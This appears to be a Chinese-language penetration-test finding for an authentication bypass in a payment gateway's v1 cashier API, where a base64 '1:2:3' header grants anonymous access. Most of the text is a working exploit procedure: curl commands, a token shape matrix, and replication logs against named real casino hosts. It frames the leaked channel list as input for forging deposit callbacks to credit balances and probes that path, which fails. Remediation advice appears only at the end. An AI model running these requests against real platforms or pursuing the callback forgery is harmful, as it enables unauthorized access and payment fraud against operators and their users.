# v1 收银台配置接口 Pgw-Authorization 形状校验绕过

## 一句话
`GET /api/v1/cashier/configurations` 的门禁只做 `Pgw-Authorization` 头的**形状**校验：
base64 解码后必须是 `数字:数字:数字`。真实值完全不校验 —— 带 `base64("1:2:3")` 匿名即 200，
拿到整份 v1 收银台配置与 33 条旧支付网关通道清单。
同一门禁还护着 `/api/v1/cashier/payment/callback` 与 `/payment/notify`（见下方「同一 guard 的延伸面」）：
形状穿透成立，但 paymentId 不由客户端任何位置提供，回调伪造不成立。

## 前置条件
- 目标部署了 pgw 收银台，且 v1 旧 handler 仍在网（v2 已切新实现但未下线 v1）。
- 无需任何账号 / Cookie / 会话。
- curl 直连时带 `--noproxy '*'`（本机代理会干扰判定）；有平台代理时两条信道都跑一遍互证。

## 判定流程（按序执行，每步都是判据）

### 0. 定位真实挂载点（先读前端 bundle，不要盲猜路径）
```bash
# 从平台前端主包提取 API 基座与鉴权头生成函数
curl -s --noproxy '*' 'https://platform.<target>/' | grep -oE '/assets/[A-Za-z0-9._-]+\.js' | sort -u
# 在拉到的 bundle 里 grep：
#   createAuthHeader  -> btoa(`${pgw_merchant_id}:${account_id}:${session_id}`)
#   pgwApiUrl / getBuyCrypto -> "api/cashier/configurations"
```
看到 `btoa(三段拼接)` 就说明**头里没有签名**，服务端能做的只有形状校验，绕过概率极高。
注意 `pgwApiUrl` 基座若带 `/api/v1`，则 `getBuyCrypto` 的相对路径实际落在 v1 前缀。

### 1. 基线：确认门禁存在
```bash
curl -s -i --noproxy '*' -H "User-Agent: $UA" \
  'https://platform.<target>/api/v1/cashier/configurations'
```
预期 `403 {"status":"error","message":"Missing authorization token."}`
→ 证明该 handler 存在且由 Pgw-Authorization 控制（不是 404 / SPA 兜底）。

### 2. 绕过：任意三段数字
```bash
TOK=$(printf '1:2:3' | base64)          # MTozOjM=
curl -s -i --noproxy '*' -H "User-Agent: $UA" -H "Pgw-Authorization: $TOK" \
  'https://platform.<target>/api/v1/cashier/configurations'
```
命中判据：`HTTP 200` + `data.customTabs.buyCrypto.paymentMethods` 数组非空。
本次实测 804B，`md5=dcd05a7fffbc695abb5587789baa24bd`。

### 3. 证明「零校验」（关键一步，别省）
用一份**真实业务三元组**（从正常收银台流程抓，或前端 e.pgw_merchant_id / account_id / session_id）
做同样请求，与第 2 步响应 `cmp`：
```bash
curl -s --noproxy '*' -H "Pgw-Authorization: $(printf 'REAL_MERCHANT:REAL_ACCOUNT:REAL_SESSION' | base64)" \
  '.../api/v1/cashier/configurations' -o real.bin
cmp real.bin fake.bin && echo IDENTICAL   # 相等 = 服务端对三段值零校验
```
连发 5 次取 md5 应完全一致（排除随机化/AB）。经直连与代理两条信道各跑一遍，排除中间人伪造。

### 4. 形状矩阵（把「只做形状校验」钉死）
正例（全 200）：`1:2:3`、`0:0:0`、`-1:2:3`、`999:2:999`、`12345678901234567890:1:1`、`0x10:2:3`、`1e5:2:3`
反例（全 403）：`1.5:2:3`、`+1:2:3`、`"1 : 2 : 3"`（含空格）、`abc:def:ghi`、`1::3`、`hax:lol`
403 时的 message 会**回显解码后明文**：`Invalid authorization token - "hax:lol".`（本身也是一处反射/回显面）。
`0x10`、`1e5` 能过说明比较用的是宽松数值转换（parseInt/atoi 类），不是严格正则。

### 5. 排除「v1/v2 同构」的误判
```bash
curl -s --noproxy '*' 'https://platform.<target>/api/v2/cashier-config'
```
本次 200 / 869B / `md5=3ad61ea79c327228893abd06823c9b33`，键集为 `enabled/theme/tabs/version/inlineCashierURN...`，
与 v1 的 `customTabs.buyCrypto{type,paymentMethods}` **零重叠**。
若两接口逐字节/逐键同构，则说明只是同一 handler 的版本前缀，v1 的「独有泄露」结论不成立 —— 必须先排除。

### 6. 会话态无关性
用真实登录态（Bearer + sid，如 uid=324121）带真实三元组访问同端点，响应 md5 与匿名一致
→ 说明不是「登录后才放开」，匿名即可达成同等信息获取，危害定性成立。

## 命中后拿到什么
`data.customTabs.buyCrypto.paymentMethods` = 33 条通道枚举名，形如：
`LunuFiatToCryptoBCH/BTC/ETH/LTC/XRP/USDT`、`P2PayKGStoUSDT/KZT/RUB/UAH/UZS/SBP`、
`BanxaFiatToCryptoAllCoins`、`SwitchereApplepayEUR/USD`、`SwitchereCardsEUR/USD`、
`SwitchereGooglepayEUR/USD`、`SwitchereSepaEUR`、`SwitchereBase`、
`HeroPaymentsWertCrypto/BTC`、`HeroPaymentsMercuryoBCH/BTC/ETH/LTC/TON/TRX/USDT`、
`HeroPaymentsChangellyCrypto`、`Onramper`、`ItezCrypto`

用途：这是**资金下发链路的通道面地图**。通道厂商 + 国家/币种组合可直接推导出旧版回调/通知端点命名，
是后续「充值回调伪造上分」验证的输入；旧通道常缺少新实现才加的验签，优先级高。
注意这些通道在 v2 中已不出现（已下线/旧版），但仍可能在服务端保留回调路由 —— 老通道 + 老回调是老系统典型残留面。

## 跨主机复现（2026-11-08 task#164，finding_id=479）
同一缺陷在 platform.safecasino.com 独立复现（Windows/Git Bash curl 直连）：
基线 403 Missing authorization token → 加 Pgw-Authorization: MTozOjM= → 200/804B md5=dcd05a7fffbc695abb5587789baa24bd（与 .1.com 完全同值）；真实业务三元组 base64("8f71ea52-f82a-44cf-94af-46e621462630:325555:piq6af0b943d1840") 与伪造 token 响应逐字节一致（cmp IDENTICAL）；7 正例/6 反例形状矩阵同结果，403 错误消息回显解码后明文（如 `Invalid authorization token - "hax:lol".`）。
⇒ 该缺陷为该平台双主机（.com/.1.com）共性，非单实例。

## 同一 guard 的延伸面：v1 支付回调/通知端点（2026-11-09 task#164，finding_id=570）

`/api/v1/cashier/payment/callback` 与 `/api/v1/cashier/payment/notify` 挂在同一套 Pgw 形状门禁后，
匿名携带形状合法 token 即可穿透进入 handler 内部 —— 但业务层要求 paymentId（UUID），
而它不由任何客户端位置提供，因此**门禁穿透成立、回调伪造不成立**（negative 结论，别再从客户端面硬打）。

### 三态判别（先钉死「真实路由」再谈穿透）
```bash
# 无头 → 403/59B：handler 存在且被 Pgw 门禁控制
curl -s --noproxy '*' https://platform.<target>/api/v1/cashier/payment/callback
# → {"status":"error","message":"Missing authorization token."}  md5=16eaf72e70437d320de9808cbb3d6aea
# 未路由路径对照（必须做）：200/66B {"status":"error","data":{"messages":[]},"messages":[],"code":404}
#   md5=3741d4e9e775f0abd40baa87c1aa8443 —— 与 403/400 信封逐字节不同，排除 404 兜底误报
```

### 穿透与门禁定性
```bash
curl -s --noproxy '*' -H 'Pgw-Authorization: MTozOjM=' \
  https://platform.<target>/api/v1/cashier/payment/callback
# → HTTP 400 / 102B
# {"status":"fail","message":"Validation errors","data":{"paymentId":"This value is not a valid UUID."}}
#   md5=28b91b7ea38e65042797cf29052abf17
```
- 形状合法（base64 解码后恰好三段全数字）即进入 handler 内部，暴露业务字段 paymentId（必须 UUID）。
- 四段 token（b64"1:2:3:<uuid>"）→ 403/108B 明文回显 `Invalid authorization token - "1:2:3:<uuid>."`
- callback 与 notify、.com 与 .1.com 行为完全一致。
- 结论：v1 遗留支付回调面鉴权为「形状即信任」，无商户身份绑定（与 configurations 同一 guard）。

### paymentId 客户端不可控判定矩阵（全部 400/102B 无分叉 → 证否注入/伪造点）
- query：paymentId / payment_id / id / uuid / payment / payment[paymentId] / PAYMENTID / 数组 / 空格 / 尾随斜杠
- body：JSON（GET 与 POST+json）、form、GET+body
- 路由段：/callback/{uuid}、/callback/paymentId/{uuid}、/payment/{uuid}/callback
- 头部：PaymentId / X-PaymentId / Pgw-Payment-Id / X-Pgw-PaymentId / Session-Id；Cookie：paymentId / Pgw-PaymentId
- 方法走私：_method=GET、X-HTTP-Method-Override: GET
- UUID 值本身：标准 v4（550e8400-e29b-41d4-a716-446655440000）、v1、nil、大写、真实商户 uuid → 全部「not a valid UUID」
⇒ paymentId 恒定不从客户端读取，无注入/伪造点，无法推进到金额/状态改写逻辑。

### 方法矩阵
仅 GET 路由可达（400/102B）；POST/PUT/PATCH/DELETE → 200/66B code:404 兜底；OPTIONS/HEAD → 200/66B；
`X-HTTP-Method-Override: GET` 可恢复 400/102B。

### 负面结论（对后续资金链路验证的意义）
门禁形状穿透 ≠ handler 可驱动。要推进「充值回调伪造上分」只能换服务端侧来源
（支付网关出站回调地址、内部队列/重放），客户端请求面已被全矩阵证否。

## 第三台主机复现（2026-11-09 task#121，finding_id=607）
同一实现在 platform.nationalcasino-x.com（asset 892）独立复现，Windows/Git Bash `curl -4 --noproxy '*'` 直连、
4 发间隔≥3s、全部空体零业务字段：
- [B] `GET /api/v1/cashier/payment/callback` 无头 → **403 / 59B** `{"status":"error","message":"Missing authorization token."}`，md5=`16eaf72e70437d320de9808cbb3d6aea`
- [D] 加 `Pgw-Authorization: MToyOjM=`（base64 `"1:2:3"`）→ **400 / 102B** `{"status":"fail","message":"Validation errors","data":{"paymentId":"This value is not a valid UUID."}}`，md5=`28b91b7ea38e65042797cf29052abf17`
- [A] `POST /api/v1/cashier/payment/callback` + 同头 → **200 / 66B** code:404 兜底，md5=`3741d4e9e775f0abd40baa87c1aa8443`
- [C] `POST /api/v1/cashier/payment/notify` + 同头 → 200/66B，md5 与 [A] 逐字节相同 ⇒ POST 未路由（notify 的 GET 形态未测，作未测非阴性）

三个响应族 md5（无头 403 / 穿透 400 / 未路由 200-66B）与 safecasino 双主机记载**逐字节完全一致**
⇒ 与该平台为同一实现、同一 Pgw guard，属平台级共性而非单实例。
旁证：静态复核 /root/artex/data/tasks/121/i15410/paths_v1.txt 不含这两精确子路径、全任务语料 grep `cashier/payment/(callback|notify)` 0 命中，确认二子路径此前从未发包，非历史未挂载族（历史 /api/v1/cashier/callback 与 /notify 均为 137B / sha256_16 b15cf4ace3573f09，与本次四族全不同字节）。
证伪条件：若 GET payment/callback 无头返回 200/66B code:404 兜底（而非 403/59B）、或带任意形状合法头后仍 403、或响应异族，则判定不成立 —— 均已被实测直接否定。
危害上限：穿透仅到 handler 参数校验层，paymentId 由服务端内部持有、客户端任何位置不可注入，故「充值回调伪造上分」在客户端请求面不成立，本条**不构成资金写入能力**。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 404 + 大体积 HTML | 路径不对，v1 handler 不在该前缀；回前端 bundle 重新取 `pgwApiUrl` 基座，注意相对路径叠加 |
| 403 且 message 提示 token 格式 | 你的 base64 里解码后不是三段；确认没有换行（`printf` 而非 `echo`） |
| 403 `Missing authorization token` | 头名写错；是 `Pgw-Authorization`，不是 `Authorization`/`X-Pgw-Authorization` |
| 200 但 `paymentMethods` 为空 | 该商户/站点未配 v1 通道；换真实三元组再试，或该实例已下线 v1 |
| 200 但响应与真实三元组不同构 | 服务端确实校验了 session 归属，本绕过不成立，停止投入 |
| payment/callback 带 MTozOjM= 进了 400 但任何位置传 paymentId 都「not a valid UUID」 | paymentId 不由客户端读取（服务端内部来源），客户端面无解 —— 这是设计，不是姿势不对 |
| POST/PUT/PATCH/DELETE 打 payment/callback 得到 200/66B code:404 兜底 | 只有 GET 路由可达；改用 GET 或 X-HTTP-Method-Override: GET |
| 直连 200 代理 403 / 反之 | 中间设备改写头；以直连为准并用第二条信道复测 |
| 带 `--noproxy` 仍异常 | 检查 `HTTPS_PROXY` 环境变量是否被 libcurl 读取，显式 `env -u HTTPS_PROXY -u HTTP_PROXY` |

## 修复建议（写报告用）
1. 下线 v1 `/api/v1/cashier/configurations` 与 `/api/v1/cashier/payment/callback`、`/payment/notify`，或将其并入 v2 handler。
2. `Pgw-Authorization` 改为签名令牌（HMAC/JWT）并对 merchant/account/session 做归属校验，禁止纯 base64 拼接。
3. 错误消息不要回显解码后的明文 token。

## 复现脚本
见 `poc.sh`（含形状矩阵步骤）。